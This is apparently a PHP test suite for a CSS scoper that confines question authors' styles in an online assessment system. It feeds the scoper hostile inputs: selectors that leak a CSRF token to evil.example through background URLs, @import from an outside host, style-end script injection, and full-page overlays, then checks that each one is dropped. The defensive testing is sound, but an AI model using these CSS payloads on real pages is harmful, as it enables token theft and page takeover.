<?php
/*
 * Regression tests for assess2/questions/CssScoper.php, which scopes question
 * writer <style> blocks to the question. Run: php tests/cli/cssscoper_test.php [-v]
 *
 * Expected outputs compare with the scoper's newlines turned into spaces.
 * If you change the scoper on purpose, check each changed output by hand
 * before updating it here.
 */

require __DIR__ . '/testlib.php';
require IMAS_ROOT . '/assess2/questions/CssScoper.php';

use IMathAS\assess2\questions\CssScoper;

function scoped(string $css, string $prefix, bool $renameKeyframes = true, bool $limitPositioning = true): string
{
    return str_replace("\n", ' ', rtrim(CssScoper::scope($css, $prefix, $renameKeyframes, $limitPositioning)));
}

/*
 * Each: [input CSS, expected output]. Rules must end up inside the prefix,
 * never on the page around it or beside it (~, +); at-rules that load or
 * define things for the whole page are dropped; and nothing in the output can
 * end the <style> block or look like a placeholder ([AB0], `math`, &amp;)
 * that later steps act on.
 */
$general = [
    'basic' => [
        'p, .a:is(b,c) > span {color:red; margin:0 auto !important} .tbl td:nth-child(2n+1)::before{content:"x {y} </style> [AB0] `z` &amp;"}',
        '.qscope1 p, .qscope1 .a:is(b,c) > span {color:red; margin:0 auto !important} .qscope1 .tbl td:nth-child(2n+1)::before {content:"x \7b y\7d  \3c /style\3e  \5b AB0] \60 z\60  \26 amp;"}'
    ],
    'root' => [
        ':root{--main:#369;--pad:1.5em} :root .a{color:var(--main)} html body p{x:y} body > p{x:y} :root:hover b{x:y} body.dark p, HTML{x:y} #questionwrap3 i{x:y}',
        '.qscope1 {} .qscope1 .a {} .qscope1 p {x:y} .qscope1 > p {x:y} .qscope1:hover b {x:y} .qscope1.dark p, .qscope1 {x:y} .qscope1 i {x:y}'
    ],
    'own prefix' => [
        '.qscope1 p{a:b} .qscope1{c:d} .qscope1.x > i{e:f} .qscope12 p{g:h}',
        '.qscope1 p {a:b} .qscope1 {c:d} .qscope1.x > i {e:f} .qscope1 .qscope12 p {g:h}'
    ],
    'media' => [
        '@media (max-width: 600px) and (width <= 30em){ .a{x:y} @supports (display:grid){ body .b{x:y} } } @layer base{p{a:b}} @container side (min-width:1px){i{a:b}}',
        '@media (max-width: 600px) and (width <= 30em) { .qscope1 .a {x:y} @supports (display:grid) { .qscope1 .b {x:y} } } @layer base { .qscope1 p {a:b} } @container side (min-width:1px) { .qscope1 i {a:b} }'
    ],
    'keyframes' => [
        '.spin{animation: spin 2s linear infinite} @keyframes spin{from{transform:rotate(0)} 50.5%, to{transform:rotate(360deg)}} .b{animation-name:spin,other;color:spin} @-webkit-keyframes pulse{0%{opacity:0}100%{opacity:1}}',
        '.qscope1 .spin {animation: spin-qscope1 2s linear infinite} @keyframes spin-qscope1 { from {transform:rotate(0)} 50.5%, to {transform:rotate(360deg)} } .qscope1 .b {animation-name:spin-qscope1,other;color:spin} @-webkit-keyframes pulse-qscope1 { 0% {opacity:0} 100% {opacity:1} }'
    ],
    'urls' => [
        '.a{background:url(img@2x.png) no-repeat, url( "b c.png" ), url(data:image/png;base64,AAAA+/=)} .b{background:URL(x.php?a=1&b=[2])}',
        '.qscope1 .a {background:url("img@2x.png") no-repeat, url( "b c.png" ), url("data:image/png;base64,AAAA+/=")} .qscope1 .b {background:url("x.php?a=1\26 b=\5b 2]")}'
    ],
    'attr' => [
        'a[href^="http"], input[type=text i]{x:y} [AB0]{x:y}',
        '.qscope1 a[ href^="http"], .qscope1 input[ type=text i] {x:y} .qscope1 [ AB0] {x:y}'
    ],
    'comments' => [
        '/* hi */ p /* in */ {color:/* c */red} <!-- i{a:b} -->',
        '.qscope1 p {color: red} .qscope1 i {a:b}'
    ],
    'escapes' => [
        '.a\:b, .\31 0, #x\{y {content:"\201C  \"q\" \A"}',
        '.qscope1 .a\3a b, .qscope1 .\31 0, .qscope1 #x\7b y {content:"\201c  \22 q\22  \a "}'
    ],
    'at-rules dropped' => [
        '@import url(https://evil/x.css); @\69mport "y"; @font-face{font-family:x;src:url(x)} @namespace svg url(x); @page{margin:0} @charset "x"; p{ok:1}',
        '.qscope1 p {ok:1}'
    ],
    'unclosed' => [
        'body{display:none',
        '.qscope1 {display:none}'
    ],
    'nesting' => [
        'body { x; div {display:none} } p{ok:1}',
        '.qscope1 p {ok:1}'
    ],
    'nesting &' => [
        'p { & ~ div {display:none} } i{ok:1}',
        '.qscope1 i {ok:1}'
    ],
    'siblings' => [
        'body ~ div{bad:1} .qscope1 ~ div{bad:2} ~ div{bad:3} + div{bad:4} :root:hover ~ div{bad:5} body + div, p{ok:1} html > body ~ x{bad:6}',
        '.qscope1 p {ok:1}'
    ],
    'comment hiding a rule' => [
        '/* { */ body { display:none } /* } */',
        '.qscope1 { display:none }'
    ],
    'comment joining url(' => [
        'p{background:ur/**/l(x y } body{bad:1} )} i{ok:1}',
        '.qscope1 i {ok:1}'
    ],
    'brace in string' => [
        'a::before{content:"} body{bad:1} x{"} i{ok:1}',
        '.qscope1 a::before {content:"\7d  body\7b bad:1\7d  x\7b "} .qscope1 i {ok:1}'
    ],
    'unterminated string' => [
        "a{content:\"x\n} body{bad:1} i{y:\"} q{ok:1}",
        '.qscope1 {bad:1} .qscope1 i {y:"\7d  q\7b ok:1\7d "}'
    ],
    'escaped url(' => [
        ':is(u\72l(a(b), x), body {bad:1} i{ok:1}',
        '.qscope1 i {ok:1}'
    ],
    'unclosed url(' => [
        'a{b:url(x y} body{bad:1} c{d:)} i{ok:1}',
        '.qscope1 a {b:url()} .qscope1 i {ok:1}'
    ],
    'paren swallowing' => [
        'a{b:( } body{bad:1} ) } i{ok:1}',
        '.qscope1 i {ok:1}'
    ],
    'brackets' => [
        'a[x="]"] , body{maybe:1} a[ , body{bad:1} ] i{ok:1}',
        '.qscope1 a[ x="]"], .qscope1 {maybe:1}'
    ],
    'stray closers' => [
        '} body{scoped:1} ; ) p{bad:1} ] i{x:1}',
        '.qscope1 {scoped:1}'
    ],
    'end tag' => [
        'p{content:"</style><script>alert(1)</script>"} </style><script>x</script> i{ok:1}',
        '.qscope1 p {content:"\3c /style\3e \3c script\3e alert(1)\3c /script\3e "} .qscope1 < /style>< script>x< /script> i {ok:1}'
    ],
    'placeholders' => [
        'x[AB0]{a:b} :is([SAB1]){a:b} p{content:"[PREVIEWLOC]"; background:url([WA:1])}',
        '.qscope1 x[ AB0] {a:b} .qscope1 :is([ SAB1]) {a:b} .qscope1 p {content:"\5b PREVIEWLOC]"; background:url("\5b WA:1]")}'
    ],
    'backticks' => [
        'p{a:`b`} i{content:"`x`"; ok:1}',
        '.qscope1 i {content:"\60 x\60 "; ok:1}'
    ],
    'media tricks' => [
        '@media url(x y { ) screen { body {bad:1} } } @media screen { @media ) { body{scoped:1} } }',
        ''
    ],
    'keyframes tricks' => [
        '@keyframes k{ from{a:b} body{bad:1} } @keyframes x y{from{a:b}} @keyframes "s"{from{a:b}} @keyframes k2{from{a:url(} to{b:c}',
        '@keyframes k-qscope1 { from {a:b} }'
    ],
    'deep nesting' => [
        '@media all{@media all{@media all{@media all{@media all{@media all{@media all{@media all{@media all{@media all{@media all{@media all{p{deep:1}}}}}}}}}}}}} i{ok:1}',
        '.qscope1 i {ok:1}'
    ],
    'empty' => [
        '',
        ''
    ],
    'nul' => [
        "p{a:b\x00}",
        '.qscope1 p {a:b}'
    ],
];
t_section('general (.qscope1)');
foreach ($general as $label => [$css, $want]) {
    t_eq($label, scoped($css, '.qscope1'), $want);
}

/*
 * With positioning limited (the default), nothing that could put the
 * question over the rest of the page: fixed/sticky positioning, large
 * z-index, anchor positioning, or indirection that could bring those in.
 */
$positioning = [
    'fixed dropped' => [
        'p { position: fixed; inset: 0; z-index: 99999; color: red }',
        '.qscope3 p { inset: 0; color: red }'
    ],
    'absolute, small z-index kept' => [
        'p { position:absolute; z-index: 5 !important; top:0 }',
        '.qscope3 p { position:absolute; z-index: 5 !important; top:0 }'
    ],
    'case and escapes' => [
        'p { position: STICKY } q { position: f\69xed } r{ p\6fsition: fixed }',
        '.qscope3 p {} .qscope3 q {} .qscope3 r {}'
    ],
    'z-index values' => [
        'p { z-index: 11 } q { z-index: -3 } r { z-index: calc(99999) } s{ z-index: 1e5 }',
        '.qscope3 p {} .qscope3 q { z-index: -3 } .qscope3 r {} .qscope3 s {}'
    ],
    'indirection' => [
        'p { --x: 5; color: var(--x); content: attr(title) } q{ color: v\61r(--y) }',
        '.qscope3 p {} .qscope3 q {}'
    ],
    'anchor and offset' => [
        'p { position-area: top; anchor-name: --a; offset-path: none; -webkit-position: fixed }',
        '.qscope3 p {}'
    ],
    'empty declarations' => [
        'p { color: red; ; background: url(a.png); font: 12px/1 "a;b" }',
        '.qscope3 p { color: red; background: url("a.png"); font: 12px/1 "a;b" }'
    ],
    'in keyframes' => [
        '@keyframes k { from { z-index: 99999; opacity: 0 } to { opacity: 1 } } p { animation: k 1s }',
        '@keyframes k-qscope3 { from { opacity: 0 } to { opacity: 1 } } .qscope3 p { animation: k-qscope3 1s }'
    ],
    'in media' => [
        '@media screen { p { position: fixed } q { color: blue } }',
        '@media screen { .qscope3 p {} .qscope3 q { color: blue } }'
    ],
    'bad declaration' => [
        'p { foo; color: red }',
        '.qscope3 p { color: red }'
    ],
    'full-page cover' => [
        'div { position: fixed; top:0; left:0; width:100vw; height:100vh; z-index: 99999; background: white }',
        '.qscope3 div { top:0; left:0; width:100vw; height:100vh; background: white }'
    ],
];
t_section('positioning limited (.qscope3)');
foreach ($positioning as $label => [$css, $want]) {
    t_eq($label, scoped($css, '.qscope3'), $want);
}

/*
 * Selectors that look outside the question, as with :has() or :is(html *),
 * could read the page (like a CSRF token's value, through attribute
 * selectors and background URLs). Those are dropped.
 */
$selectors = [
    'csrf token via :is(html:has())' => [
        'p:is(html:has(input[name="csrfp_token"][value^="a"]) *) { background: url(https://evil.example/a) }',
        ''
    ],
    'nested :not' => [
        'p:not(html:not(:has(input[value^="a"])) *) { background: url("https://evil.example/a") }',
        ''
    ],
    ':where(body:has())' => [
        'p:where(body:has(a[href*="uid=5"]) p) { color: red }',
        ''
    ],
    'html:has(~)' => [
        'html:has(~ div input[value^="a"]) p { color: red }',
        ''
    ],
    'body:has(+)' => [
        'body:has(+ * [value^="a"]) p { background-image: url(//evil.example/b) }',
        ''
    ],
    'nth-child of' => [
        'p:nth-child(1 of html:has([value^=a]) *) { color: red }',
        ''
    ],
    'all: unset' => [
        ':root { --x: 1 } * { all: unset }',
        '.qscope3 {} .qscope3 * { all: unset }'
    ],
    'image-set' => [
        'p { background: image-set("https://evil.example/c" 1x) }',
        '.qscope3 p { background: image-set("https://evil.example/c" 1x) }'
    ],
    'prefix sibling' => [
        '.qscope3 ~ p { color: red } .qscope3, body { color: blue }',
        '.qscope3, .qscope3 { color: blue }'
    ],
    ':has(~) inside' => [
        'p:has(~ x) {color:red}',
        '.qscope3 p:has(~ x) {color:red}'
    ],
    'in @media' => [
        '@media screen { p:is(html.foo *) { color: red } }',
        ''
    ],
    '@container style()' => [
        '@container style(--x: 1) { p { color: red } }',
        '@container style(--x: 1) { .qscope3 p { color: red } }'
    ],
    '@supports selector()' => [
        '@supports selector(:has(a)) { p:is(:root:has(meta[name=x][content^=a]) *) { background:url(https://evil.example/d) } }',
        ''
    ],
    '@scope' => [
        '@scope (html) { p { color: red } }',
        ''
    ],
    'html variants' => [
        'html { color: red } html, x { } html body > p {a:b} html:is(*) ~ p {c:d}',
        '.qscope3 { color: red } .qscope3, .qscope3 x {} .qscope3 > p {a:b}'
    ],
    ':is(html, body)' => [
        ':is(html, body) :is(input[value^=a]) ~ * {x:y}',
        '.qscope3 :is(html, body) :is(input[ value^=a]) ~ * {x:y}'
    ],
    'nesting &' => [
        '& { color: red } p { & ~ q { color: red } }',
        ''
    ],
    ':scope' => [
        ':scope { color: red }',
        '.qscope3 :scope { color: red }'
    ],
    ':host, ::slotted' => [
        ':host { color: red } ::slotted(p) {color:red}',
        '.qscope3 :host { color: red } .qscope3 ::slotted(p) {color:red}'
    ],
    ':is(prefix) ~' => [
        '* { } :is(.qscope3) ~ * {a:b}',
        '.qscope3 * {} .qscope3 :is(.qscope3) ~ * {a:b}'
    ],
    'escaped colon' => [
        'html\3a has(x) p {a:b}',
        '.qscope3 html\3a has(x) p {a:b}'
    ],
];
t_section('selector attacks (.qscope3)');
foreach ($selectors as $label => [$css, $want]) {
    t_eq($label, scoped($css, '.qscope3'), $want);
}

// each selector alone, as "$sel {color:red}" with prefix .q
$dropped = [
    'p:is(html:has(input[value*="abc"]) *)',
    'html:has(~ input[value^="a"])',
    'html:has(+ p)',
    'body:not(:has(~ p))',
    'html:is(:has(+ p))',
    'p:not(body.x *)',
    'p:where(form > *)',
    'p:is(input ~ *)',
    'p:IS(html *)',
    'p:\69s(html *)',
    'p:-webkit-any(html *)',
    'p:nth-child(1 of html:has(input) *)',
    'p:nth-last-child(n of form *)',
    'p:has(:is(html[lang] *))',
    'p:has(> :not(form *))',
    'html:nth-child(2 of :not(input[value^="a"]))',
    'html:not(:nth-last-child(1 of div))',
    'p:nth-of-type(1 of .x)',
    'p:nth-child(.x)',
    'p[a=b:is(html *)]',
    'p:is(a/**/b)',
    '~ p',
    'html ~ p',
];
$kept = [
    'p' => '.q p',
    'html' => '.q',
    'body.x > p' => '.q.x > p',
    ':root:hover p' => '.q:hover p',
    'html:has(> p.a) span' => '.q:has(> p.a) span',
    'body:has(p:nth-child(2n+1), [class~="b"])' => '.q:has(p:nth-child(2n+1), [ class~="b"])',
    'html:not(.a, .b):is(:hover)' => '.q:not(.a, .b):is(:hover)',
    'p:has(~ span + b)' => '.q p:has(~ span + b)',
    'li:nth-child(2n + 1)' => '.q li:nth-child(2n + 1)',
    'li:nth-child(-n+3):not( .a , [data-x|="y"] )' => '.q li:nth-child(-n+3):not( .a , [ data-x|="y"] )',
    'li:nth-child(even of .a:not(.b))' => '.q li:nth-child(even of .a:not(.b))',
    'li:nth-last-of-type(2n-1)' => '.q li:nth-last-of-type(2n-1)',
    ':is(ul, ol) > li:where(.a.b)::before' => '.q :is(ul, ol) > li:where(.a.b)::before',
    'p:lang(en, "fr")' => '.q p:lang(en, "fr")',
    'a[href^="http"]:not([target])' => '.q a[ href^="http"]:not([ target])',
    'p:has(a:is(.x, .y) > b)' => '.q p:has(a:is(.x, .y) > b)',
    'html:nth-child(2)' => '.q:nth-child(2)',
];
t_section('single selectors (.q)');
foreach ($dropped as $sel) {
    t_eq("dropped: $sel", scoped("$sel {color:red}", '.q'), '');
}
foreach ($kept as $sel => $want) {
    t_eq("kept: $sel", scoped("$sel {color:red}", '.q'), "$want {color:red}");
}
t_eq('one bad selector in a list drops only itself', scoped('p:is(html *), b {color:red}', '.q'), '.q b {color:red}');

t_section('options');
$options = [
    'keyframes not renamed' => [
        '.spin{animation: spin 2s linear infinite} @keyframes spin{from{transform:rotate(0)} 50.5%, to{transform:rotate(360deg)}} .b{animation-name:spin,other;color:spin} @-webkit-keyframes pulse{0%{opacity:0}100%{opacity:1}}',
        '.qscope1 .spin {animation: spin 2s linear infinite} @keyframes spin { from {transform:rotate(0)} 50.5%, to {transform:rotate(360deg)} } .qscope1 .b {animation-name:spin,other;color:spin} @-webkit-keyframes pulse { 0% {opacity:0} 100% {opacity:1} }'
    ],
    'positioning not limited' => [
        'p { position: fixed; inset: 0; z-index: 99999; color: red }',
        '.qscope3 p { position: fixed; inset: 0; z-index: 99999; color: red }'
    ],
    'indirection not limited' => [
        'p { --x: 5; color: var(--x); content: attr(title) } q{ color: v\61r(--y) }',
        '.qscope3 p { --x: 5; color: var(--x); content: attr(title) } .qscope3 q { color: v\61 r(--y) }'
    ],
];
t_eq('keyframes not renamed', scoped($options['keyframes not renamed'][0], '.qscope1', false), $options['keyframes not renamed'][1]);
t_eq('positioning not limited', scoped($options['positioning not limited'][0], '.qscope3', true, false), $options['positioning not limited'][1]);
t_eq('indirection not limited', scoped($options['indirection not limited'][0], '.qscope3', true, false), $options['indirection not limited'][1]);

t_section('prefix');
t_eq('.q1', scoped('p{a:b}', '.q1'), '.q1 p {a:b}');
foreach (['q1', '.q 1', '.1q', '.q,p', '#q', '', '.q{}'] as $prefix) {
    t_eq('bad prefix ' . json_encode($prefix) . ' gives nothing', scoped('p{a:b}', $prefix), '');
}

/*
 * Scoping CSS that's already scoped should change nothing but whitespace
 * (the scoper adds a space after "[" and "<"), and an empty url() becoming
 * url(""). The question sandbox scopes styles once in the frame and again
 * for the page's copy of the solution, without renaming keyframes again.
 */
t_section('rescoping');
foreach ([[$general, '.qscope1'], [$positioning, '.qscope3'], [$selectors, '.qscope3']] as [$cases, $prefix]) {
    foreach ($cases as $label => [$css, $want]) {
        $once = CssScoper::scope($css, $prefix);
        $twice = CssScoper::scope($once, $prefix, false);
        $norm = function ($s) {
            return trim(preg_replace('/\s+/', ' ', str_replace('url("")', 'url()', $s)));
        };
        t_eq("rescoping $label", $norm($twice), $norm($once));
    }
}

/*
 * Random CSS-ish input, from pieces likely to confuse a tokenizer. Whatever
 * the input, each output line must be one of: an allowed at-rule opening a
 * block, a keyframe step, a selector starting with the prefix (ending in ","
 * if more follow), or "}" closing a block; with braces balanced, quotes
 * paired, no selector stepping sideways from the prefix, and no text that
 * later steps act on.
 */
t_section('fuzz');
mt_srand(12345);
$parts = array(
    'body', 'html', ':root', '.qscope1', 'p', 'div', '.a', '#b', '*', '~', '+', '>', ',', ' ', ' ',
    '{', '}', '{', '}', '(', ')', '[', ']', ';', ':', '"', "'", "\\", "\n", '/*', '*/',
    'url(', "u\\72l(", '@media', '@import', '@keyframes', '@font-face', 'x', 'from', 'to', '50%',
    'display:none', '&', '`', '<', '</style>', '[AB0]', '<!--', '-->', ':is(', ':has(', '|',
    "\\7b ", "\\{", 'screen', 'k', 'animation:k', "\0", "\x80", 'position:fixed', 'z-index:99',
    'var(', '--x:', '@supports', '@layer'
);
$sel = '\.qscope1(?![\w\-])[^{},]*';
$step = '(from|to|[\d.]+%)';
$iterations = 200000;
$fuzzFail = 0;
$nonempty = 0;
for ($t = 0; $t < $iterations; $t++) {
    $css = '';
    for ($k = mt_rand(1, 25); $k > 0; $k--) {
        $css .= $parts[mt_rand(0, count($parts) - 1)];
    }
    // alternate the options: the frame scopes without renaming or limits
    $opts = $t % 2 ? [true, true] : [false, false];
    $out = CssScoper::scope($css, '.qscope1', ...$opts);
    if ($out === '') {
        continue;
    }
    $nonempty++;
    $why = '';
    if (preg_match('/\[[A-Za-z]|`|&|<[A-Za-z\/!]/', $out)) {
        $why = 'trigger text';
    }
    // strings out of the way, then check the structure line by line
    $bare = preg_replace('/"[^"\n]*"/', '^', $out);
    if (strpos($bare, '"') !== false || strpos($bare, "'") !== false) {
        $why = 'unpaired quote';
    }
    // bracketed parts too: commas inside them don't split selectors
    do {
        $bare = preg_replace('/\([^()]*\)|\[[^\[\]]*\]/', '^', $bare, -1, $cnt);
    } while ($cnt > 0);
    $depth = 0;
    foreach (explode("\n", $bare) as $line) {
        if ($line === '') {
            continue;
        }
        if ($line === '}') {
            if (--$depth < 0) {
                $why = 'unbalanced';
            }
        } else if (preg_match('/^@(media|supports|container|layer|(-[a-z]+-)?keyframes) [^{};]*\{$/', $line)) {
            $depth++;
        } else if (preg_match('/^' . $step . '(\s*,\s*' . $step . ')* \{[^{}]*\}$/', $line)) {
            // keyframe step
        } else if (preg_match('/^' . $sel . ',$/', $line)) {
            // selector, more follow
        } else if (preg_match('/^' . $sel . ' \{[^{}]*\}$/', $line)) {
            // last selector and its block
        } else {
            $why = "line: $line";
        }
    }
    if ($depth !== 0) {
        $why = 'unbalanced at end';
    }
    if (preg_match('/^\.qscope1(?![\w\-])[^\s>{,]*\s*[~+|]/m', $bare)) {
        $why = 'sibling selector';
    }
    if ($why !== '') {
        $fuzzFail++;
        if ($fuzzFail <= 5) {
            t_failed("fuzz case $t ($why)", 'in:  ' . t_show($css) . "\n      out: " . t_show($out));
        }
    }
}
t_ok("fuzz: $iterations inputs, $nonempty with output", $fuzzFail === 0, "$fuzzFail failed");
// a fuzzer that only ever produces nothing tests nothing
t_ok('fuzz produced output', $nonempty > 1000, "only $nonempty");

t_done();
